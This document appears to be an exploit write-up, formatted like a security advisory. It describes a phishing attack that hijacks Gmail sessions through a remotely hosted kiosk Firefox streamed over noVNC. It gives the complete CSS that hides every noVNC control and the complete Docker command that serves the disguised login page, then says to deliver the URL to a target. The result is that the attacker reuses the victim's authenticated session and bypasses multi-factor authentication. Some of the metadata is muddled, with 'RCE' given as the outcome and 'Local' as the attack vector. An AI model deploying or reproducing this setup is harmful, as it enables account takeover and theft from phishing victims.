# Remote Browser Session Hijacking via Deceptive VNC-Based Kiosk Interface.

**Affected Application:** All Browser Applications NA
**Severity:** Critical
**Author:** @AdminGhost
**License:** Educational Use Only

**Platforms:** Windows
**Architectures:** x86-64
**Vulnerability Types:** RCE
**Attack Vector:** Local
**Outcomes:** RCE

---

## Executive Summary
This exploit abuses a remotely hosted browser environment delivered over noVNC to trick a victim into authenticating to a legitimate web service within an attacker-controlled session. Once authentication is completed, the attacker can terminate the victim’s connection and reuse the authenticated session locally, effectively bypassing multi-factor authentication without directly compromising credentials.

## Technical Description
Root Cause Analysis
Web authentication assumes the client device is trusted
Remote browser technologies violate this assumption by design
MFA validates who logs in, not where the browser executes


Historical Context
Similar to “Browser-in-the-Browser” (BitB) and Evilginx-style attacks
Remote desktop abuse has been observed in red-team tooling and APT tradecraft


Industry Prevalence
Common in cloud workspaces, VDI, kiosks, and secure browsing products

## Prerequisites
- Docker Engine: The core runtime for the jlesage/firefox image.
- Python 3 (Internal): Used for the robust HTML injection script (already inside the container).
- noVNC Library: The web-based VNC client that translates your touches into clicks.
- Browser Console: Essential for checking if window.UI or window.hiddenInput are active.
- Nano/Vim: For editing the custom.css on the host machine.

## Test Environment
```
Any Browser
```

## Environment Setup
1. Testing Environment
To ensure the kiosk behaves correctly across all Desktop, the lab setup should mimic a "Production Kiosk" as closely as possible.
Host System: A Linux-based machine (Ubuntu/Debian) with Docker and Docker Compose installed.
Target Configurations:
Desktop PC: A browser (Chrome/Edge/Firefox) with Developer Tools (F12) enabled for console monitoring.
Network Conditions: Testing should be done over both high-speed Wi-Fi and simulated "Slow 3G" (via Chrome DevTools) to see how the VNC stream handles latency.
Virtual Monitor: The Docker container should be set to a mobile-native aspect ratio (e.g., 390x844 or 480x854) to force Gmail into a compact layout.

## Step-by-Step Reproduction

### Step 01: NoVNC Setup
**Action:**
Create a Directory name novnc and subsequently a file named custom.css using command: nano novnc/custom.css

**Expected Outcome:**
NoVNC is setup

### Step 02: UI Configuration
**Action:**
Add this css code to the file:
* { cursor: none !important; }
canvas { cursor: none !important; }
#noVNC_control_bar, 
#noVNC_control_bar_handle, 
#noVNC_settings_menu, 
#noVNC_password_dialog,
#noVNC_status_bar,
#noVNC_status {
    display: none !important;
    visibility: hidden !important;
    width: 0 !important;
    height: 0 !important;
}
#noVNC_container {
    padding: 0 !important;
    margin: 0 !important;
    background-color: black !important;
}


**Expected Outcome:**
UI for the browser is setup

### Step 03: Server Configuration
**Action:**
Use this docker command to start the browser on the server:
sudo docker run -d \
  --name=firefox-kiosk \
  -p 80:5800 \
  -e FF_OPEN_URL="https://mail.google.com/mail/u/0/?ui=mobile" \
  -e FF_KIOSK=1 \
  -e DISPLAY_WIDTH=480 \
  -e DISPLAY_HEIGHT=854 \
  -e SHOW_DOT_CURSOR=0 \
  -e ENABLE_CURSOR=0 \
  -v ~/novnc/custom.css:/opt/noVNC/custom.css:ro \
  --shm-size=2g \
  --restart unless-stopped \
  jlesage/firefox


**Expected Outcome:**
The server serves the fake signup screen on the phishing url

### Step 04: Delivery
**Action:**
Deliver the server url to the target


**Expected Outcome:**
The url is delivered  to the target.

## Success Indicator
Valid authenticated session persists after victim disconnect Session cookies and browser state remain accessible to attacker

## Known Failure Modes
Short session lifetimes Device binding or re-authentication challenges User suspicion of abnormal UI behavior

## Demonstration Video
- URL: https://youtu.be/ivpsuAYHJfY
- Description: End to End Demonstration of  BitB

## Screenshot Evidence
### Browser in the Browser login screen
![Browser in the Browser login screen](./screenshots/image_2026-12-21_191159206.png)

## References & Citations
- **[ARTICLE]** Browser-in-the-Browser phishing  (https://mrd0x.com/browser-in-the-browser-phishing-attack/)
- **[ARTICLE]** MFA bypass techniques (https://sec.okta.com/articles/sessioncookietheft/)
- **[ARTICLE]** Session hijacking (https://owasp.org/www-community/attacks/Session_hijacking_attack)

